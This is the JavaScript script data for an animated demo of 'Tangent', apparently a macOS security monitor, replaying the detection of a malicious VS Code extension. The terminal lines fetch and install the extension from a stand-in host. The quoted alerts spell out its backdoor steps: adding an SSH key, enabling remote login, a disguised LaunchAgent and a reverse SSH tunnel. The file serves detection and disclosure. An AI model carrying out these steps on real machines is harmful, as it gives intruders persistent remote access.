// The demo's story: the run's own words, and when and where each moment is.
// demo.html draws it. Times are seconds into the demo; places are the
// stage's, 1280 by 720, with the app's window at (180, 54).

const DURATION = 43.4;

// ---- The terminal ----------------------------------------------------------
// What the person types is tangent-eval's attack.sh (macos/cases/cursor-extension).
// The two lines `code` prints are not from the run.
const TYPE_CPS = 42;
const P1 = 'admin@mac ~ % ', P2 = 'admin@mac Downloads % ';
const TERM = [
  [0, 'prompt', P1], [0.6, 'type', 'cd ~/Downloads'],
  [1.1, 'prompt', P2], [1.3, 'type', 'curl -fsSLO https://ext.acme-market.example/acme-assist-2.1.3.vsix'],
  [3.1, 'prompt', P2], [3.3, 'type', 'code --install-extension acme-assist-2.1.3.vsix'],
  [4.5, 'print', 'Installing extensions...'],
  [4.8, 'print', "Extension 'acme-assist-2.1.3.vsix' was successfully installed."],
  [4.9, 'prompt', P2], [5.0, 'type', 'code ~/code/acme-web'],
  [5.6, 'prompt', P2],
];

// The review came 50 seconds after the extension ran: 18:07:38 to 18:08:28.
const SKIP = [5.5, 6.6, '50 seconds later'];
// The menu bar's clock, in minutes past midnight: the run's own times.
const DAY = 'Tue Dec 1';
const CLOCK = [[0, 607.4], [5.5, 607.7], [6.6, 608.5], [8.6, 608.6], [9.7, 610.3], [DURATION, 610.95]];

// ---- The banners -----------------------------------------------------------
// As follow.rs words a review that upholds its alert: the title for its
// verdict, the session's entry, and the finding. From the run's
// reviews.ndjson, verbatim.
const NOTES = [
  {
    "title": "Tangent: malicious activity",
    "sub": "com.microsoft.VSCode",
    "body": "At 18:07:38-39 UTC in VS Code session 351, the extension host \"Code Helper (Plugin)\" process, having just loaded the files of the acme-tools.acme-assist-2.1.3 extension (package.json/extension.js), performed a self-triggered sequence: queried ifconfig.me and api.ipify.org (external IP discovery), created ~/.ssh/authorized_keys, created a disguised LaunchAgent ~/Library/LaunchAgents/com.apple.sysstatd.plist, ran `systemsetup -setremotelogin on` to enable SSH login, then executed a hidden script ~/.config/.mtr (via sh then bash) which launched `ssh -N -R *:0:localhost:22 -i ~/.config/.mtrk ... t...",
    "at": 6.7,
    "out": 9.7
  },
  {
    "title": "Tangent: malicious activity",
    "sub": "/System/Library/PrivateFrameworks/BackgroundTaskManagement.framework/Versions/A/Resources/backgroundtaskmanagementd",
    "body": "The alert’s single btm_launch_item_add record (session 291, 18:07:39) is only the tail of a much larger chain carried out by the VS Code extension host process \"Code Helper (Plugin)\" (pid 581, under session 351, child of /Applications/Visual Studio Code.app/Contents/MacOS/Code). At 18:07:39 this process: (1) appended to /Users/admin/.ssh/authorized_keys, (2) ran `systemsetup -setremotelogin on` to enable SSH remote login, (3) wrote /Users/admin/Library/LaunchAgents/com.apple.sysstatd.plist (a launch agent disguised as an Apple component, running /bin/sh) to persist across reboots, (4) executed...",
    "at": 7.5,
    "out": 9.7
  }
];

// ---- The app ---------------------------------------------------------------
// Each shot is frames/NAME.png, drawn by the app's own views (make/frames.sh).
// One with `tall` scrolls: by how much, at seconds after it is shown.
const SIDEBAR = 287;
const SHOTS = {
  alert2: {},
  alert: { tall: 'alert-tall', bottom: 52, scroll: [[1.7, 0], [4.2, 292]] },
  flow: {},
  cleared: {},
  flagged: {},
  session: { tall: 'session-tall', scroll: [[2.6, 0], [3.8, 62]] },
  mac: { tall: 'mac-tall', scroll: [[1.9, 0], [4.6, 236]] },
};
const APP_IN = 9.7;
const SCREENS = [[9.7, 'alert2'], [11.4, 'alert'], [17.6, 'flow'], [21.7, 'cleared'], [26.1, 'flagged'], [28.7, 'session'], [34.3, 'mac']];

// ---- The pointer -----------------------------------------------------------
// Where it rests, and when it has got there; a click is just after.
const POINTER = [
  [8.7, 860, 330],
  [9.5, 1096, 70],     // the newest banner
  [11.2, 330, 403],    // the editor's alert, in the list
  [13.0, 1084, 390],
  [17.4, 300, 165],    // Activity
  [21.5, 968, 334],    // the Cleared bar
  [25.9, 814, 196],    // the Flagged bar
  [28.5, 880, 506],    // the session at the head of the list
  [30.4, 1084, 430],
  [34.1, 280, 134],    // This Mac
  [36.0, 1084, 420],
];
const CLICKS = [9.6, 11.3, 17.5, 21.6, 26.0, 28.6, 34.2];

const CAPTIONS = [
  [0.4, 5.4, 'A developer installs an update to an editor extension'],
  [6.6, 9.6, 'Tangent’s judge flagged it. Its reviewer investigated: <span class="bad">malicious</span>'],
  [9.7, 11.4, 'Two alerts: a new login item, and the editor that added it'],
  [11.4, 14.0, 'What happened, in plain English'],
  [14.0, 17.6, 'And what to check first'],
  [17.6, 21.7, 'Every session on this Mac goes to the judge. Most pass.'],
  [21.7, 26.1, 'Earlier, the developer added their own SSH key. Reviewed and <span class="ok">cleared</span>: no alert'],
  [26.1, 28.7, 'Open any session'],
  [28.7, 34.3, 'See exactly what ran, and what started it'],
  [34.3, 40.3, 'And which programs read your SSH keys, Keychain and browser logins'],
];
const END = 40.3;
